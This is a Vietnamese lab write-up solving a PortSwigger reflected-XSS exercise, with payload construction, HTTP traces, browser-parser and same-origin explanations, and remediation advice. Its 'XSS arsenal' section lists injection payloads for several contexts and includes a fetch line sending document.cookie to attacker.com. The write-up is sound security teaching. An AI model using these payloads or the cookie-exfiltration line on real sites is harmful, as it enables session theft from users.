# Lab: Reflected XSS into HTML context with nothing encoded

## Objective
Thực thi thành công một câu lệnh JavaScript tùy ý (Proof of Concept: hàm `alert()`) trong phiên duyệt web của người dùng thông qua lỗ hổng Reflected XSS trên chức năng tìm kiếm blog của ứng dụng.

---

## Approach

Quá trình giải quyết bài toán tuân thủ nghiêm ngặt phương pháp luận 4 bước trong kiểm thử thâm nhập ứng dụng web và thi đấu CTF:

### Bước 1: Thăm dò điểm phản hồi (Reconnaissance & Reflection Tracing)
- Trong môi trường thực tế, việc nhập ngay một payload chứa `<script>` có thể kích hoạt WAF (Web Application Firewall) hoặc bị hệ thống IDS/IPS ghi log và chặn IP.
- Phương pháp chuẩn mực là nhập một chuỗi vô hại nhưng có tính duy nhất (Unique Canary / Probe String):
  ```text
  probe1337
  ```
- Quan sát phản hồi HTTP để xác nhận chuỗi này có được máy chủ in trả ngược lại (reflect) lên trang web hay không.

### Bước 2: Phân tích Ngữ cảnh DOM (DOM Context Identification)
- Sau khi gửi tìm kiếm, mở bộ công cụ nhà phát triển bằng phím `F12` (hoặc `Ctrl + U` để xem mã nguồn gốc).
- Dùng `Ctrl + F` tìm kiếm chuỗi `probe1337`.
- Vị trí phản hồi trong mã nguồn HTML được xác định chính xác như sau:
  ```html
  <h1>0 search results for 'probe1337'</h1>
  ```
- **Xác định ngữ cảnh**:
  - Dữ liệu nằm trực tiếp giữa thẻ mở `<h1>` và thẻ đóng `</h1>`.
  - Đây là **Ngữ cảnh nội dung văn bản (HTML Body Context)**.
  - Điểm thuận lợi: Dữ liệu không bị giam giữ bên trong bất kỳ thuộc tính nào (như `value="..."` hay `href="..."`), cũng không nằm trong khối mã kịch bản `<script>`.

### Bước 3: Đánh giá cơ chế phòng thủ (Defense Character Probing)
- Gửi một chuỗi kiểm tra các ký tự điều khiển cú pháp HTML:
  ```text
  probe<>"'&1337
  ```
- Kiểm tra mã nguồn HTML trả về từ máy chủ:
  - Nếu chuyển thành: `&lt;&gt;&quot;&#x27;&amp;` $\rightarrow$ Ứng dụng đã thực hiện mã hóa thực thể HTML (HTML Entity Encoding), an toàn trước XSS cơ bản.
  - Nếu giữ nguyên: `<>"'&` $\rightarrow$ Ứng dụng hoàn toàn không có bộ lọc hay mã hóa (`nothing encoded`). Mọi ký tự điều khiển đều được chuyển thẳng đến trình duyệt.

### Bước 4: Xây dựng Payload (Payload Construction)
- Vì đang ở HTML Body Context và các ký tự `<` cùng `>` không bị lọc, cách thức trực tiếp nhất là mở một thẻ `<script>` độc lập để chuyển quyền điều khiển từ trình vẽ HTML sang trình thông dịch JavaScript.

---

## Step-by-Step Solution

1. Truy cập vào bài lab được cấp phát.
2. Tại thanh tìm kiếm (Search), nhập payload:
   ```html
   <script>alert(1)</script>
   ```
3. Bấm **Search** hoặc nhấn phím `Enter`.
4. Yêu cầu HTTP gửi đi (HTTP Request):
   ```http
   GET /?search=%3Cscript%3Ealert(1)%3C/script%3E HTTP/1.1
   Host: [lab-id].web-security-academy.net
   User-Agent: Mozilla/5.0 ...
   Accept: text/html,application/xhtml+xml...
   ```
5. Phản hồi từ máy chủ (HTTP Response):
   ```http
   HTTP/1.1 200 OK
   Content-Type: text/html; charset=utf-8

   ...
   <section class="blog-header">
       <h1>0 search results for '<script>alert(1)</script>'</h1>
   </section>
   ...
   ```
6. Trình duyệt phân tích cú pháp mã HTML, kích hoạt hộp thoại `alert(1)`. Bài lab được giải quyết thành công (**Solved**).

---

## Why It Works (Mổ xẻ chuyên sâu bản chất kỹ thuật)

### 1. Cỗ máy phân tích cú pháp HTML của trình duyệt (HTML Parser State Machine)
Trình duyệt web phân tích tài liệu HTML theo chuẩn W3C/HTML5 bằng một cỗ máy trạng thái (State Machine):
- **Trạng thái đọc dữ liệu (Data State)**: Khi đọc chuỗi `<h1>0 search results for '`, trình duyệt gom từng ký tự lại thành một `Text Node` để hiển thị chữ lên màn hình.
- **Trạng thái mở thẻ (Tag Open State)**: Khi con trỏ đọc gặp ký tự dấu mở ngoặc nhọn `<`:
  - Trình duyệt ngay lập tức đổi trạng thái: Dừng việc gom chữ hiển thị, chuyển sang nhận diện tên thẻ.
- **Trạng thái đọc thẻ Script (Script Data State)**:
  - Khi đọc tiếp các ký tự `s-c-r-i-p-t` và gặp dấu đóng thẻ `>`, trình duyệt nhận diện đây là thẻ `<script>`.
  - **Hành vi ngắt luồng (Parsing Interruption)**: Trình duyệt tạm dừng hoàn toàn tiến trình xây dựng cây DOM (DOM Tree Building), trao toàn quyền điều khiển trang web cho **Trình thông dịch JavaScript (JavaScript Engine)** (như V8 trên Chrome hoặc SpiderMonkey trên Firefox).
  - JavaScript Engine biên dịch và chạy hàm `alert(1)`.
  - Sau khi gặp thẻ đóng `</script>`, trình duyệt mới quay trở lại Data State để vẽ tiếp phần còn lại của trang web.

### 2. Sự nhập nhằng giữa Dữ liệu (Data) và Mã lệnh (Code)
- Căn nguyên của mọi lỗ hổng Injection (XSS, SQL Injection, Command Injection...) đều nằm ở nguyên lý: **Hệ thống không phân biệt được ranh giới giữa dữ liệu do người dùng cung cấp và mã lệnh của hệ thống**.
- Máy chủ đã ghép trực tiếp chuỗi của người dùng vào khuôn mẫu HTML bằng phép nối chuỗi (String Concatenation). Khi gửi về client, trình duyệt không thể biết ký tự `<` đó là do lập trình viên viết hay do kẻ tấn công gửi lên.

### 3. Bản chất an ninh: Phá vỡ Chính sách cùng nguồn (Same-Origin Policy - SOP)
- **Same-Origin Policy (SOP)** là bức tường lửa quan trọng nhất của trình duyệt: Nó ngăn chặn mã script từ trang `attacker.com` đọc dữ liệu hoặc thực hiện hành động trên `target.com`.
- **Cơ chế vượt qua SOP của XSS**:
  - Đoạn mã độc không nằm trên `attacker.com`, mà được chính máy chủ của `target.com` trả về trong phản hồi HTTP.
  - Do đó, trình duyệt xác định đoạn mã này **thuộc về cùng nguồn (Same-Origin)** với `target.com`.
  - Kết quả: Đoạn mã độc sở hữu toàn bộ đặc quyền của trang web:
    - Có thể đọc các cookie phiên không có cờ `HttpOnly` qua `document.cookie`.
    - Có thể đọc/sửa đổi toàn bộ cây DOM (thay đổi giao diện, chèn form phishing).
    - Có thể gửi các request ngầm qua `fetch()` hoặc `XMLHttpRequest` để chuyển tiền, đổi mật khẩu hoặc đánh cắp token CSRF danh nghĩa của nạn nhân.

---

## HỘP ĐỒ NGHỀ XSS TOÀN DIỆN (THE XSS ARSENAL)

Bảng tra cứu và giải thích chi tiết các loại vũ khí XSS theo từng ngữ cảnh thực chiến:

### Nhóm 1: Các thẻ độc lập tự động thực thi (Dùng trong HTML Body Context)
1. **`<script>alert(1)</script>`**
   - *Cơ chế*: Thẻ kịch bản chính thống của HTML. Ép trình duyệt ngắt luồng HTML parser và chạy JS Engine.
   - *Nhược điểm*: Dễ bị bộ lọc (WAF) chặn từ khóa `script`.
2. **`<img src=x onerror=alert(1)>`**
   - *Cơ chế*: Thuộc tính `src=x` trỏ tới đường dẫn ảnh lỗi $\rightarrow$ Kích hoạt sự kiện lỗi `onerror` chạy hàm `alert(1)`.
   - *Ưu điểm*: Tự động chạy 100% khi vừa mở trang, không chứa từ khóa `script` và `onload`.
3. **`<svg onload=alert(1)>`**
   - *Cơ chế*: Thẻ đồ họa vector nội tuyến (Inline SVG). Phần tử hoàn thành việc vẽ trên DOM mà không cần tải tài nguyên ngoài $\rightarrow$ Tự động kích hoạt sự kiện `onload` ngay lập tức.
   - *Ưu điểm*: Cực kỳ ngắn gọn, tự động nổ mã.

### Nhóm 2: Thuộc tính sự kiện (Dùng trong Attribute Context khi bị cấm `<` và `>`)
1. **`" onfocus="alert(1)" autofocus="`**
   - `"`: Đóng thuộc tính cũ (ví dụ `value=""`).
   - `onfocus="alert(1)"`: Sự kiện kích hoạt khi con trỏ chuột/bàn phím nhảy vào ô.
   - `autofocus`: Thuộc tính HTML5 ép trình duyệt tự động trỏ chuột vào ô này ngay khi vừa mở trang $\rightarrow$ Kích hoạt `onfocus` tự động mà nạn nhân không cần bấm chuột!
   - `="`: Bắt cặp với dấu ngoặc kép thừa phía sau của mã HTML gốc để tránh lỗi cú pháp.
2. **`" onmouseover="alert(1)" x="`**
   - Kích hoạt khi con trỏ chuột của người dùng vô tình rê (lướt) ngang qua phần tử.
3. **`" onclick="alert(1)" x="`**
   - Kích hoạt khi người dùng click chuột vào phần tử.

### Nhóm 3: Giao thức đặc biệt (Dùng trong URL Context: `href="..."`, `src="..."`)
1. **`javascript:alert(1)`**
   - *Cơ chế*: Giao thức giả (Pseudo-protocol). Khi người dùng nhấp vào liên kết, trình duyệt thực thi đoạn mã phía sau dấu hai chấm thay vì chuyển trang.
   - *Ưu điểm*: Hoàn toàn không cần đến bất kỳ ký tự nào như `<`, `>`, `"`, `'`.

### Nhóm 4: Phá vỡ chuỗi trong JavaScript (Dùng trong Script Context: `var x = '...';`)
1. **`'; alert(1); //`**
   - `'`: Đóng chuỗi ký tự ban đầu.
   - `;`: Kết thúc câu lệnh JS cũ.
   - `alert(1);`: Câu lệnh mới được thực thi độc lập.
   - `//`: Ký hiệu ghi chú (comment) trong JS, vô hiệu hóa toàn bộ đoạn code thừa phía sau để tránh lỗi cú pháp (Syntax Error).

### Nhóm 5: Các hàm PoC & Đánh cắp dữ liệu
1. **`alert(1)`**: Hộp thoại thông báo chứng minh XSS.
2. **`print()`**: Hàm mở cửa sổ in ấn. Dùng để thay thế `alert()` trên Google Chrome (từ bản 92 trở đi) khi tấn công qua cross-origin iframe (vì Chrome chặn `alert` trong iframe khác nguồn).
3. **`fetch('https://attacker.com/steal?data=' + encodeURIComponent(document.cookie))`**: Gửi yêu cầu HTTP ngầm để tuồn cookie phiên về máy chủ của hacker.

---

## Final Result

- Hộp thoại `alert(1)` được kích hoạt thành công trên trình duyệt.
- Thanh địa chỉ hiển thị URL khai thác:
  ```text
  https://[lab-id].web-security-academy.net/?search=%3Cscript%3Ealert(1)%3C%2Fscript%3E
  ```
- Bài lab chuyển sang trạng thái: **"Congratulations, you solved the lab!"**.

---

## What I Learned (Kinh nghiệm đúc kết & Phương pháp luận)

1. **Phương pháp luận Recon**: Luôn gửi một chuỗi Canary (`probe1337`) để xác định chính xác vị trí phản hồi và kiểm tra bộ lọc trước khi ném payload thực tế.
2. **Quy luật Ngữ cảnh**: Vị trí HTML Body Context là ngữ cảnh đơn giản nhất vì kẻ tấn công không cần phải "vượt ngục" khỏi bất kỳ dấu ngoặc kép `"` hay dấu nháy đơn `'` nào.
3. **Phân biệt Reflected XSS**:
   - Mã độc không được lưu vào cơ sở dữ liệu.
   - Mã độc chỉ chạy khi nạn nhân truy cập vào một URL được chế tạo sẵn (thường thông qua tấn công Phishing hoặc chia sẻ liên kết).
4. **Giải pháp phòng chống triệt để cho Lập trình viên (Remediation)**:
   - Tuyệt đối không nối chuỗi thô dữ liệu người dùng vào mã HTML.
   - Áp dụng **Context-aware Output Encoding** trước khi đưa dữ liệu ra màn hình:
     - Chuyển `<` thành `&lt;`
     - Chuyển `>` thành `&gt;`
     - Chuyển `&` thành `&amp;`
     - Chuyển `"` thành `&quot;`
     - Chuyển `'` thành `&#x27;`
   - Khi đó, nếu người dùng nhập `<script>alert(1)</script>`, mã nguồn trả về sẽ là:
     ```html
     <h1>0 search results for '&lt;script&gt;alert(1)&lt;/script&gt;'</h1>
     ```
     Trình duyệt hiểu các ký tự `&lt;` và `&gt;` chỉ là văn bản thuần túy, sẽ vẽ dòng chữ `<script>alert(1)</script>` ra màn hình mà **không bao giờ thực thi mã**.
